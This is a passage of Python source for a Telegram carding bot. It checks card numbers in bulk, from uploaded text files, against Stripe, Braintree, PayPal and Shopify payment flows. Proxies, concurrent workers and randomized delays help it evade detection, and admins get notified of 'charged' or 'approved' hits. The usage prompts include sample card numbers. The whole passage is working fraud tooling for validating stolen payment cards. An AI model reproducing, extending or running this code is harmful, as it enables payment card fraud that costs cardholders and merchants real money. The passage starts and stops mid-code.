            "📝 <code>/st1 CC|MM|YY|CVV</code>"
        ), parse_mode='html')
        return

    cards = extract_cc(card_input)
    if not cards:
        await event.reply(premium_emoji("❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐂𝐚𝐫𝐝 𝐅𝐨𝐫𝐦𝐚𝐭!</b>"), parse_mode='html')
        return

    card = cards[0]
    status = await event.reply(premium_emoji(
        f"⏳ <b>𝐂𝐡𝐞𝐜𝐤𝐢𝐧𝐠...</b>\n\n💳 <code>{card}</code>"
    ), parse_mode='html')

    start = datetime.now()
    loop = asyncio.get_event_loop()
    result = await loop.run_in_executor(_executor, _secret_check_card, card)
    took = (datetime.now() - start).total_seconds()

    add_daily_scan(user_id, 1)
    is_vip = user_id in ADMIN_ID
    stripe_card = result.get('stripe_card', {})

    if result['status'] == 'APPROVED':
        real_response = result.get('message', 'Payment method added successfully')
        msg = _build_approved_msg(card, took, first_name, username, is_vip,
                                   stripe_card=stripe_card, real_response=real_response)
        await status.edit(premium_emoji(msg), parse_mode='html')
        await notify_admins_hit(user_id, username, first_name, "Stripe Auth", "Charged")
    else:
        real_response = result.get('message', 'Card Declined')
        msg = _build_declined_msg(card, took, first_name, username, is_vip,
                                   stripe_card=stripe_card, real_response=real_response)
        await status.edit(premium_emoji(msg), parse_mode='html')


@bot.on(events.NewMessage(pattern=r'/mst'))
async def mst_command(event):
    user_id = event.sender_id
    sender = await event.get_sender()
    first_name = sender.first_name or "User"
    username = sender.username or ""

    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>𝐘𝐨𝐮 𝐀𝐫𝐞 𝐁𝐀𝐍𝐍𝐄𝐃!</b>"), parse_mode='html')
        return

    if not is_gateway_active("stripe"):
        await gateway_maintenance_reply(event, "stripe")
        return

    if not event.reply_to_msg_id:
        await event.reply(premium_emoji(
            "💎 <b>𝐌𝐚𝐬𝐬 𝐂𝐡𝐞𝐜𝐤𝐞𝐫</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "📝 𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 𝐚 .txt 𝐟𝐢𝐥𝐞 𝐰𝐢𝐭𝐡 <code>/mst</code>\n"
            "💡 𝐅𝐨𝐫𝐦𝐚𝐭: <code>CC|MM|YY|CVV</code>"
        ), parse_mode='html')
        return

    reply = await event.get_reply_message()
    if not reply.file or not reply.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ <b>𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .𝐭𝐱𝐭 𝐅𝐢𝐥𝐞!</b>"), parse_mode='html')
        return

    status = await event.reply(premium_emoji("📂 <b>𝐃𝐨𝐰𝐧𝐥𝐨𝐚𝐝𝐢𝐧𝐠...</b>"), parse_mode='html')

    try:
        fp = await reply.download_media()
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        os.remove(fp)

        cards = extract_cc(content)
        if not cards:
            await status.edit(premium_emoji("❌ <b>𝐍𝐨 𝐂𝐚𝐫𝐝𝐬 𝐅𝐨𝐮𝐧𝐝!</b>"), parse_mode='html')
            return

        ok, remaining = check_daily_limit(user_id)
        if not ok:
            await status.edit(premium_emoji(f"⚠️ <b>𝐃𝐚𝐢𝐥𝐲 𝐋𝐢𝐦𝐢𝐭 𝐑𝐞𝐚𝐜𝐡𝐞𝐝!</b>"), parse_mode='html')
            return

        user_limits = get_user_limits(user_id)
        per_file = user_limits['per_file']
        if per_file > 0 and len(cards) > per_file:
            cards = cards[:per_file]
        if remaining > 0 and len(cards) > remaining:
            cards = cards[:remaining]

        ACTIVE_MST[user_id] = {'stop': False}
        total_cards = len(cards)
        hits = []
        declines = 0
        start = datetime.now()

        def build_scan_text(processed=0, approved=0, declined=0, current_card="-", response="-"):
            return premium_emoji(
                f"💎 <b>𝐌𝐚𝐬𝐬 𝐂𝐡𝐞𝐜𝐤𝐞𝐫</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"⚡ <b>𝐒𝐜𝐚𝐧𝐧𝐢𝐧𝐠 𝐈𝐧 𝐏𝐫𝐨𝐠𝐫𝐞𝐬𝐬...</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"💳 <b>𝐂𝐂:</b> <code>{current_card}</code>\n"
                f"📝 <b>𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞:</b> <code>{response}</code>"
            )

        def build_scan_buttons(processed=0, approved=0, declined=0, current_card="-", response="-"):
            cc_short = current_card if len(current_card) <= 30 else current_card[:30] + "..."
            resp_short = response if len(response) <= 30 else response[:30] + "..."
            return [
                [Button.inline(f"Progress: {processed}/{total_cards}", b"noop", icon=5445146408153806223)],
                [Button.inline(f"Statistics:", b"noop", icon=5445146408153806223)],
                [Button.inline(f" Approved: {approved}  |  Declined: {declined}", b"noop", icon=5444987348334965906)],
                [Button.inline(f"{cc_short}", b"noop", icon=5447453226498552490)],
                [Button.inline(f"{resp_short}", b"noop", icon=5343649643685240676)],
                [Button.inline(f"Req By : {first_name[:20]}", b"noop", icon=5445174334031166029)],
                [Button.inline("[ 𝐒𝐭𝐨𝐩 𝐂𝐡𝐞𝐜𝐤 ]", b"stop_scan", style="danger", icon=4915853119839011973)],
            ]

        try:
            await status.edit(build_scan_text(), buttons=build_scan_buttons(),
                              parse_mode='html', link_preview=False)
        except Exception as e:
            logger.error(f"[mst init] {e}")

        await notify_admins_start(user_id, username, first_name, "Stripe Auth", total_cards)

        for i, card in enumerate(cards, 1):
            if ACTIVE_MST.get(user_id, {}).get('stop'):
                break
            loop = asyncio.get_event_loop()
            result = await loop.run_in_executor(_executor, _secret_check_card, card)
            add_daily_scan(user_id, 1)

            if result['status'] == 'APPROVED':
                hits.append(card)
                real_response = result.get('message', 'Payment method added successfully')
                msg = _build_approved_msg(
                    card, (datetime.now() - start).total_seconds(),
                    first_name, username, user_id in ADMIN_ID,
                    stripe_card=result.get('stripe_card', {}),
                    real_response=real_response
                )
                try:
                    await bot.send_message(user_id, premium_emoji(msg), parse_mode='html', link_preview=False)
                except Exception:
                    pass
                await notify_admins_hit(user_id, username, first_name, "Stripe Auth", "Charged")
                current_response = "Approved ✅"
            else:
                declines += 1
                current_response = result.get('message', 'Card Declined')[:40]

            try:
                await status.edit(
                    build_scan_text(i, len(hits), declines, card, current_response),
                    buttons=build_scan_buttons(i, len(hits), declines, card, current_response),
                    parse_mode='html', link_preview=False
                )
            except FloodWaitError as e:
                await asyncio.sleep(e.seconds)
            except Exception:
                pass

            await asyncio.sleep(random.uniform(2.0, 4.0))

        took = (datetime.now() - start).total_seconds()
        stopped = ACTIVE_MST.get(user_id, {}).get('stop', False)
        ACTIVE_MST.pop(user_id, None)

        header = "🛑 <b>𝐒𝐭𝐨𝐩𝐩𝐞𝐝</b>" if stopped else "✅ <b>𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞</b>"
        final_text = premium_emoji(
            f"{header}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📊 <b>𝐓𝐨𝐭𝐚𝐥:</b> {len(cards)}\n"
            f"✅ <b>𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝:</b> {len(hits)}\n"
            f"❌ <b>𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝:</b> {declines}\n"
            f"⏱️ <b>𝐓𝐨𝐨𝐤:</b> {took:.1f}𝐬"
        )
        try:
            await status.edit(final_text, buttons=None, parse_mode='html')
        except Exception:
            pass

    except Exception as e:
        ACTIVE_MST.pop(user_id, None)
        logger.error(f"[mst] {e}")
        try:
            await status.edit(premium_emoji(f"❌ <b>𝐄𝐫𝐫𝐨𝐫:</b> {str(e)[:100]}"),
                              buttons=None, parse_mode='html')
        except Exception:
            pass


# ═══════════════════════════════════════════════════════════════
#              🏦 BRAINTREE 3DS2 (/b3)
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern=r'/b3(?:\s+(.+))?'))
async def b3_command(event):
    user_id = event.sender_id
    sender = await event.get_sender()
    first_name = sender.first_name or "User"
    username = sender.username or ""

    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>𝐘𝐨𝐮 𝐀𝐫𝐞 𝐁𝐀𝐍𝐍𝐄𝐃!</b>"), parse_mode='html')
        return

    if not is_gateway_active("braintree"):
        await gateway_maintenance_reply(event, "braintree")
        return

    ok, remaining = check_daily_limit(user_id)
    if not ok:
        await event.reply(premium_emoji("⚠️ <b>𝐃𝐚𝐢𝐥𝐲 𝐋𝐢𝐦𝐢𝐭 𝐑𝐞𝐚𝐜𝐡𝐞𝐝!</b>"), parse_mode='html')
        return

    text = event.pattern_match.group(1)
    card_input = None
    if text:
        card_input = text.strip()
    elif event.reply_to_msg_id:
        reply = await event.get_reply_message()
        if reply and reply.text:
            card_input = reply.text.strip()

    if not card_input:
        await event.reply(premium_emoji(
            "🏦 <b>𝐁𝐫𝐚𝐢𝐧𝐭𝐫𝐞𝐞 𝟑𝐃𝐒𝟐 𝐂𝐡𝐞𝐜𝐤𝐞𝐫</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "📝 <code>/b3 CC|MM|YY|CVV</code>\n"
            "💡 <code>/b3 4519932164576142|02|2030|417</code>"
        ), parse_mode='html')
        return

    cards = extract_cc(card_input)
    if not cards:
        await event.reply(premium_emoji("❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐂𝐚𝐫𝐝 𝐅𝐨𝐫𝐦𝐚𝐭!</b>"), parse_mode='html')
        return

    card = cards[0]
    status = await event.reply(premium_emoji(
        f"⏳ <b>𝐂𝐡𝐞𝐜𝐤𝐢𝐧𝐠 𝐁𝐫𝐚𝐢𝐧𝐭𝐫𝐞𝐞 𝟑𝐃𝐒𝟐...</b>\n\n💳 <code>{card}</code>"
    ), parse_mode='html')

    start_ts = time.time()
    loop = asyncio.get_event_loop()
    result = await loop.run_in_executor(_executor, _braintree_check_card, card)
    took = time.time() - start_ts

    add_daily_scan(user_id, 1)
    is_vip = user_id in ADMIN_ID

    msg = _build_braintree_msg(
        card, took, first_name, username, is_vip,
        result.get('status', 'ERROR'),
        result.get('message', 'N/A'),
        result.get('enrolled', 'UNKNOWN'),
        result.get('bin_info', {})
    )

    try:
        await status.edit(premium_emoji(msg), parse_mode='html')
    except Exception:
        try:
            await bot.send_message(user_id, premium_emoji(msg), parse_mode='html')
        except Exception:
            pass

    if result.get('status') in ('PASSED', 'OTP_REQUIRED'):
        try:
            await notify_admins_hit(user_id, username, first_name, "Braintree", result.get('status'))
        except Exception:
            pass

# ═══════════════════════════════════════════════════════════════
#              💳 PAYPAL CHECKER COMMANDS (/pp /mpp)
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern=r'/pp(?:\s+(.+))?'))
async def pp_command(event):
    user_id = event.sender_id
    sender = await event.get_sender()
    first_name = sender.first_name or "User"
    username = sender.username or ""

    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>𝐘𝐨𝐮 𝐀𝐫𝐞 𝐁𝐀𝐍𝐍𝐄𝐃!</b>"), parse_mode='html')
        return

    if not is_gateway_active("paypal"):
        await gateway_maintenance_reply(event, "paypal")
        return

    ok, remaining = check_daily_limit(user_id)
    if not ok:
        await event.reply(premium_emoji("⚠️ <b>𝐃𝐚𝐢𝐥𝐲 𝐋𝐢𝐦𝐢𝐭 𝐑𝐞𝐚𝐜𝐡𝐞𝐝!</b>"), parse_mode='html')
        return

    text = event.pattern_match.group(1)
    card_input = None
    if text:
        card_input = text.strip()
    elif event.reply_to_msg_id:
        reply = await event.get_reply_message()
        if reply and reply.text:
            card_input = reply.text.strip()

    if not card_input:
        await event.reply(premium_emoji(
            "💳 <b>𝐏𝐚𝐲𝐏𝐚𝐥 𝐂𝐡𝐞𝐜𝐤𝐞𝐫</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "📝 <code>/pp CC|MM|YY|CVV</code>\n"
            "💡 <code>/pp 4985032171124872|11|28|642</code>"
        ), parse_mode='html')
        return

    cards = extract_cc(card_input)
    if not cards:
        await event.reply(premium_emoji("❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐂𝐚𝐫𝐝 𝐅𝐨𝐫𝐦𝐚𝐭!</b>"), parse_mode='html')
        return

    card = cards[0]
    status = await event.reply(premium_emoji(
        f"⏳ <b>𝐂𝐡𝐞𝐜𝐤𝐢𝐧𝐠 𝐏𝐚𝐲𝐏𝐚𝐥...</b>\n\n💳 <code>{card}</code>"
    ), parse_mode='html')

    start = datetime.now()
    loop = asyncio.get_event_loop()
    result = await loop.run_in_executor(_executor, _paypal_check_card, card)
    took = (datetime.now() - start).total_seconds()

    add_daily_scan(user_id, 1)
    is_vip = user_id in ADMIN_ID

    msg = _build_paypal_msg(
        card, took, first_name, username, is_vip,
        result.get('status', 'ERROR'),
        result.get('message', 'N/A'),
        result.get('bin_info', {}),
        price=result.get('price')
    )

    try:
        await status.edit(premium_emoji(msg), parse_mode='html')
    except Exception:
        try:
            await bot.send_message(user_id, premium_emoji(msg), parse_mode='html')
        except Exception:
            pass

    if result.get('status') in ('CHARGED', 'APPROVED'):
        try:
            await notify_admins_hit(user_id, username, first_name, "PayPal", result.get('status'))
        except Exception:
            pass


@bot.on(events.NewMessage(pattern=r'/mpp'))
async def mpp_command(event):
    user_id = event.sender_id
    sender = await event.get_sender()
    first_name = sender.first_name or "User"
    username = sender.username or ""

    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>𝐁𝐀𝐍𝐍𝐄𝐃!</b>"), parse_mode='html')
        return

    if not is_gateway_active("paypal"):
        await gateway_maintenance_reply(event, "paypal")
        return

    if not event.reply_to_msg_id:
        await event.reply(premium_emoji(
            "💳 <b>𝐏𝐚𝐲𝐏𝐚𝐥 𝐌𝐚𝐬𝐬</b>\n\n📝 𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .txt with <code>/mpp</code>"
        ), parse_mode='html')
        return

    reply = await event.get_reply_message()
    if not reply.file or not reply.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ <b>𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .𝐭𝐱𝐭!</b>"), parse_mode='html')
        return

    ok, remaining = check_daily_limit(user_id)
    if not ok:
        await event.reply(premium_emoji("⚠️ <b>𝐃𝐚𝐢𝐥𝐲 𝐋𝐢𝐦𝐢𝐭!</b>"), parse_mode='html')
        return

    status = await event.reply(premium_emoji("📂 <b>𝐃𝐨𝐰𝐧𝐥𝐨𝐚𝐝𝐢𝐧𝐠...</b>"), parse_mode='html')
    try:
        fp = await reply.download_media()
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        os.remove(fp)
        cards = extract_cc(content)
        if not cards:
            await status.edit(premium_emoji("❌ <b>𝐍𝐨 𝐂𝐚𝐫𝐝𝐬!</b>"), parse_mode='html')
            return

        user_limits = get_user_limits(user_id)
        per_file = user_limits['per_file']
        if per_file > 0 and len(cards) > per_file:
            cards = cards[:per_file]
        if remaining > 0 and len(cards) > remaining:
            cards = cards[:remaining]

        ACTIVE_MST[user_id] = {'stop': False}
        total_cards = len(cards)
        hits = []
        declines = 0
        start = datetime.now()

        def build_scan_text(processed=0, approved=0, declined=0, current_card="-", response="-"):
            return premium_emoji(
                f"💳 <b>𝐏𝐚𝐲𝐏𝐚𝐥 𝐌𝐚𝐬𝐬</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"⚡ <b>𝐒𝐜𝐚𝐧𝐧𝐢𝐧𝐠 𝐈𝐧 𝐏𝐫𝐨𝐠𝐫𝐞𝐬𝐬...</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"💳 <b>𝐂𝐂:</b> <code>{current_card}</code>\n"
                f"📝 <b>𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞:</b> <code>{response}</code>"
            )

        def build_scan_buttons(processed=0, approved=0, declined=0, current_card="-", response="-"):
            cc_short = current_card if len(current_card) <= 30 else current_card[:30] + "..."
            resp_short = response if len(response) <= 30 else response[:30] + "..."
            return [
                [Button.inline(f"Progress: {processed}/{total_cards}", b"noop", icon=5445146408153806223)],
                [Button.inline(f"Statistics:", b"noop", icon=5445146408153806223)],
                [Button.inline(f" Approved: {approved}  |  Declined: {declined}", b"noop", icon=5444987348334965906)],
                [Button.inline(f"{cc_short}", b"noop", icon=5447453226498552490)],
                [Button.inline(f"{resp_short}", b"noop", icon=5343649643685240676)],
                [Button.inline(f"Req By : {first_name[:20]}", b"noop", icon=5445174334031166029)],
                [Button.inline("[ 𝐒𝐭𝐨𝐩 𝐂𝐡𝐞𝐜𝐤 ]", b"stop_scan", style="danger", icon=4915853119839011973)],
            ]

        try:
            await status.edit(build_scan_text(), buttons=build_scan_buttons(),
                              parse_mode='html', link_preview=False)
        except Exception as e:
            logger.error(f"[mpp init] {e}")

        await notify_admins_start(user_id, username, first_name, "PayPal", total_cards)

        for i, card in enumerate(cards, 1):
            if ACTIVE_MST.get(user_id, {}).get('stop'):
                break
            loop = asyncio.get_event_loop()
            result = await loop.run_in_executor(_executor, _paypal_check_card, card)
            add_daily_scan(user_id, 1)

            if result['status'] == 'CHARGED':
                hits.append(card)
                msg = _build_paypal_msg(
                    card, (datetime.now() - start).total_seconds(),
                    first_name, username, user_id in ADMIN_ID,
                    result.get('status', 'CHARGED'),
                    result.get('message', 'success'),
                    result.get('bin_info', {}),
                    price=result.get('price')
                )
                try:
                    await bot.send_message(user_id, premium_emoji(msg), parse_mode='html', link_preview=False)
                except Exception:
                    pass
                await notify_admins_hit(user_id, username, first_name, "PayPal", "Charged")
                current_response = "Charged 💎"
            else:
                declines += 1
                current_response = (result.get('message', 'Declined') or 'Declined')[:40]

            try:
                await status.edit(
                    build_scan_text(i, len(hits), declines, card, current_response),
                    buttons=build_scan_buttons(i, len(hits), declines, card, current_response),
                    parse_mode='html', link_preview=False
                )
            except FloodWaitError as e:
                await asyncio.sleep(e.seconds)
            except Exception:
                pass

            await asyncio.sleep(random.uniform(1.5, 3.0))

        took = (datetime.now() - start).total_seconds()
        stopped = ACTIVE_MST.get(user_id, {}).get('stop', False)
        ACTIVE_MST.pop(user_id, None)

        header = "🛑 <b>𝐒𝐭𝐨𝐩𝐩𝐞𝐝</b>" if stopped else "✅ <b>𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞</b>"
        final_text = premium_emoji(
            f"{header}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📊 <b>𝐓𝐨𝐭𝐚𝐥:</b> {len(cards)}\n"
            f"✅ <b>𝐂𝐡𝐚𝐫𝐠𝐞𝐝:</b> {len(hits)}\n"
            f"❌ <b>𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝:</b> {declines}\n"
            f"⏱️ <b>𝐓𝐨𝐨𝐤:</b> {took:.1f}𝐬"
        )
        try:
            await status.edit(final_text, buttons=None, parse_mode='html')
        except Exception:
            pass

    except Exception as e:
        ACTIVE_MST.pop(user_id, None)
        logger.error(f"[mpp] {e}")
        try:
            await status.edit(premium_emoji(f"❌ <b>𝐄𝐫𝐫𝐨𝐫:</b> {str(e)[:100]}"),
                              buttons=None, parse_mode='html')
        except Exception:
            pass


# ═══════════════════════════════════════════════════════════════
#              🛍️ SHOPIFY (/sh /msh)
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern=r'/sh(?:\s+(.+))?'))
async def shopify_single(event):
    user_id = event.sender_id
    sender = await event.get_sender()
    first_name = sender.first_name or "User"
    username = sender.username or ""

    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>𝐘𝐨𝐮 𝐀𝐫𝐞 𝐁𝐀𝐍𝐍𝐄𝐃!</b>"), parse_mode='html')
        return

    if not is_gateway_active("shopify"):
        await gateway_maintenance_reply(event, "shopify")
        return

    ok, remaining = check_daily_limit(user_id)
    if not ok:
        await event.reply(premium_emoji("⚠️ <b>𝐃𝐚𝐢𝐥𝐲 𝐋𝐢𝐦𝐢𝐭!</b>"), parse_mode='html')
        return

    text = event.pattern_match.group(1)
    card_input = None
    if text:
        card_input = text.strip()
    elif event.reply_to_msg_id:
        reply = await event.get_reply_message()
        if reply and reply.text:
            card_input = reply.text.strip()

    if not card_input:
        await event.reply(premium_emoji(
            "🛍️ <b>𝐒𝐡𝐨𝐩𝐢𝐟𝐲 𝐂𝐡𝐞𝐜𝐤𝐞𝐫</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "📝 <code>/sh CC|MM|YY|CVV</code>\n"
            "💡 <code>/sh 5522043349953776|10|29|057</code>\n"
            "⚠️ 𝐍𝐞𝐞𝐝 𝐏𝐫𝐨𝐱𝐲: /addproxy"
        ), parse_mode='html')
        return

    cards = extract_cc(card_input)
    if not cards:
        await event.reply(premium_emoji("❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐂𝐚𝐫𝐝!</b>"), parse_mode='html')
        return

    proxies = get_user_proxies(user_id)
    if not proxies:
        await event.reply(premium_emoji("⚠️ <b>𝐍𝐨 𝐏𝐫𝐨𝐱𝐢𝐞𝐬!</b>\n\n📝 <code>/addproxy</code>"), parse_mode='html')
        return

    sites = load_sites()
    if not sites:
        await event.reply(premium_emoji("⚠️ <b>𝐍𝐨 𝐒𝐢𝐭𝐞𝐬!</b>"), parse_mode='html')
        return

    card = cards[0]
    status = await event.reply(premium_emoji(
        f"⏳ <b>𝐂𝐡𝐞𝐜𝐤𝐢𝐧𝐠 𝐒𝐡𝐨𝐩𝐢𝐟𝐲...</b>\n\n💳 <code>{card}</code>"
    ), parse_mode='html')

    start = datetime.now()
    result = await check_card_with_retry_worker(card, sites, proxies)
    took = (datetime.now() - start).total_seconds()

    add_daily_scan(user_id, 1)
    is_vip = user_id in ADMIN_ID
    price_value = result.get('price_value', 0)

    msg = _build_shopify_msg(
        card, took, first_name, username, is_vip,
        result['status'], result['message'],
        result.get('site', '-'), price_value,
        attempts=1, gateway=result.get('gateway', 'Shopify')
    )
    await status.edit(premium_emoji(msg), parse_mode='html')

    if result['status'] in ('Charged', 'Approved'):
        await notify_admins_hit(user_id, username, first_name, "Shopify", result['status'])


@bot.on(events.NewMessage(pattern=r'/msh'))
async def shopify_mass(event):
    user_id = event.sender_id
    sender = await event.get_sender()
    first_name = sender.first_name or "User"
    username = sender.username or ""

    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>𝐁𝐀𝐍𝐍𝐄𝐃!</b>"), parse_mode='html')
        return

    if not is_gateway_active("shopify"):
        await gateway_maintenance_reply(event, "shopify")
        return

    if not event.reply_to_msg_id:
        await event.reply(premium_emoji(
            "🛍️ <b>𝐒𝐡𝐨𝐩𝐢𝐟𝐲 𝐌𝐚𝐬𝐬</b>\n\n📝 𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .txt with <code>/msh</code>"
        ), parse_mode='html')
        return

    reply = await event.get_reply_message()
    if not reply.file or not reply.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ <b>𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .𝐭𝐱𝐭!</b>"), parse_mode='html')
        return

    proxies = get_user_proxies(user_id)
    if not proxies:
        await event.reply(premium_emoji("⚠️ <b>𝐍𝐨 𝐏𝐫𝐨𝐱𝐢𝐞𝐬!</b>"), parse_mode='html')
        return

    sites = load_sites()
    if not sites:
        await event.reply(premium_emoji("⚠️ <b>𝐍𝐨 𝐒𝐢𝐭𝐞𝐬!</b>"), parse_mode='html')
        return

    ok, remaining = check_daily_limit(user_id)
    if not ok:
        await event.reply(premium_emoji("⚠️ <b>𝐃𝐚𝐢𝐥𝐲 𝐋𝐢𝐦𝐢𝐭!</b>"), parse_mode='html')
        return

    status = await event.reply(premium_emoji("📂 <b>𝐃𝐨𝐰𝐧𝐥𝐨𝐚𝐝𝐢𝐧𝐠...</b>"), parse_mode='html')
    try:
        fp = await reply.download_media()
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        os.remove(fp)
        cards = extract_cc(content)
        if not cards:
            await status.edit(premium_emoji("❌ <b>𝐍𝐨 𝐂𝐚𝐫𝐝𝐬!</b>"), parse_mode='html')
            return

        user_limits = get_user_limits(user_id)
        per_file = user_limits['per_file']
        if per_file > 0 and len(cards) > per_file:
            cards = cards[:per_file]
        if remaining > 0 and len(cards) > remaining:
            cards = cards[:remaining]

        SHOPIFY_PENDING[user_id] = {
            'cards': cards,
            'sites': sites,
            'proxies': proxies,
        }

        await status.edit(premium_emoji(
            f"🛍️ <b>𝐒𝐡𝐨𝐩𝐢𝐟𝐲 𝐌𝐚𝐬𝐬</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📊 𝐂𝐚𝐫𝐝𝐬: {len(cards)}\n"
            f"🌐 𝐒𝐢𝐭𝐞𝐬: {len(sites)}\n"
            f"🔌 𝐏𝐫𝐨𝐱𝐢𝐞𝐬: {len(proxies)}\n"
            f"🚀 𝐒𝐭𝐚𝐫𝐭𝐢𝐧𝐠..."
        ), parse_mode='html')

        await _run_shopify_mass(user_id, first_name, username)
    except Exception as e:
        logger.error(f"[msh] {e}")
        await status.edit(premium_emoji(f"❌ <b>𝐄𝐫𝐫𝐨𝐫:</b> {str(e)[:100]}"), parse_mode='html')


async def _run_shopify_mass(user_id, first_name, username):
    data = SHOPIFY_PENDING.get(user_id)
    if not data:
        return
    cards = data['cards']
    sites = data['sites']
    proxies = data['proxies']

    SHOPIFY_ACTIVE[user_id] = {'stop': False}
    total = len(cards)

    charged_list = []
    approved_list = []
    declined_list = []
    errors_list = []

    start = datetime.now()
    processed = [0]
    lock = asyncio.Lock()

    worker_count = min(worker_manager.get_workers(), max(1, total))

    def build_text(processed_n=0, current_card="-", response="-"):
        return premium_emoji(
            f"🛍️ <b>𝐒𝐡𝐨𝐩𝐢𝐟𝐲 𝐌𝐚𝐬𝐬</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"⚡ <b>𝐒𝐜𝐚𝐧𝐧𝐢𝐧𝐠... ({worker_count} 🔥)</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💳 <b>𝐂𝐂:</b> <code>{current_card}</code>\n"
            f"📝 <b>𝐑𝐞𝐬𝐩:</b> <code>{response}</code>"
        )

    def build_buttons(processed_n=0, current_card="-", response="-"):
        cc_short = current_card if len(current_card) <= 30 else current_card[:30] + "..."
        r_short = response if len(response) <= 30 else response[:30] + "..."
        return [
            [Button.inline(f"Progress: {processed_n}/{total}", b"noop", icon=5445146408153806223)],
            [Button.inline(f"⚡ Workers: {worker_count}", b"noop", icon=5219943216781995020)],
            [Button.inline(
                f"💎 {len(charged_list)} | ✅ {len(approved_list)} | ❌ {len(declined_list)} | ⚠️ {len(errors_list)}",
                b"noop", icon=5444987348334965906)],
            [Button.inline(f"{cc_short}", b"noop", icon=5447453226498552490)],
            [Button.inline(f"{r_short}", b"noop", icon=5343649643685240676)],
            [Button.inline("[ 𝐒𝐭𝐨𝐩 𝐂𝐡𝐞𝐜𝐤 ]", b"shopify_stop", style="danger",
                           icon=4915853119839011973)],
        ]

    try:
        msg = await bot.send_message(
            user_id, build_text(), buttons=build_buttons(),
            parse_mode='html', link_preview=False
        )
    except Exception as e:
        logger.error(f"[shopify mass init] {e}")
        SHOPIFY_ACTIVE.pop(user_id, None)
        return

    await notify_admins_start(user_id, username, first_name, "Shopify", total)

    queue = asyncio.Queue()
    for c in cards:
        await queue.put(c)

    last_edit = [0]

    async def worker():
        while True:
            if SHOPIFY_ACTIVE.get(user_id, {}).get('stop'):
                return
            try:
                card = queue.get_nowait()
            except asyncio.QueueEmpty:
                return
            try:
                result = await check_card_with_retry_worker(card, sites, proxies)
            except Exception as e:
                logger.error(f"[worker] {e}")
                result = {'status': 'Error', 'message': str(e)[:100],
                          'card': card, 'site': '-', 'price': '$0.00',
                          'price_value': 0}

            try:
                add_daily_scan(user_id, 1)
            except Exception:
                pass

            st = result.get('status', 'Error')
            async with lock:
                processed[0] += 1
                resp_text = (result.get('message') or '-')[:40]
                if st == 'Charged':
                    charged_list.append(result)
                elif st == 'Approved':
                    approved_list.append(result)
                elif st == 'Declined':
                    declined_list.append(result)
                else:
                    errors_list.append(result)
                n = processed[0]

            if st in ('Charged', 'Approved'):
                try:
                    await _send_shopify_hit(user_id, result)
                    await notify_admins_hit(user_id, username, first_name, "Shopify", st)
                except Exception as e:
                    logger.error(f"[send hit] {e}")

            now_ts = time.time()
            if now_ts - last_edit[0] >= 3 or n == total:
                last_edit[0] = now_ts
                try:
                    await msg.edit(
                        build_text(n, card, resp_text),
                        buttons=build_buttons(n, card, resp_text),
                        parse_mode='html', link_preview=False
                    )
                except FloodWaitError as e:
                    await asyncio.sleep(e.seconds)
                except Exception:
                    pass
            queue.task_done()

    workers = [asyncio.create_task(worker()) for _ in range(worker_count)]
    await asyncio.gather(*workers, return_exceptions=True)

    took = (datetime.now() - start).total_seconds()
    stopped = SHOPIFY_ACTIVE.get(user_id, {}).get('stop', False)
    SHOPIFY_ACTIVE.pop(user_id, None)
    SHOPIFY_PENDING.pop(user_id, None)

    SHOPIFY_SESSION_RESULTS[user_id] = {
        'charged': charged_list,
        'approved': approved_list,
        'declined': declined_list,
        'errors': errors_list,
        'total': total,
        'checked': processed[0],
        'start_time': start.timestamp(),
        'last_card': '',
        'last_response': '',
        'last_price': '$0.00',
    }

    header = "🛑 <b>𝐒𝐭𝐨𝐩𝐩𝐞𝐝</b>" if stopped else "✅ <b>𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞</b>"
    final_text = premium_emoji(
        f"{header}\n"
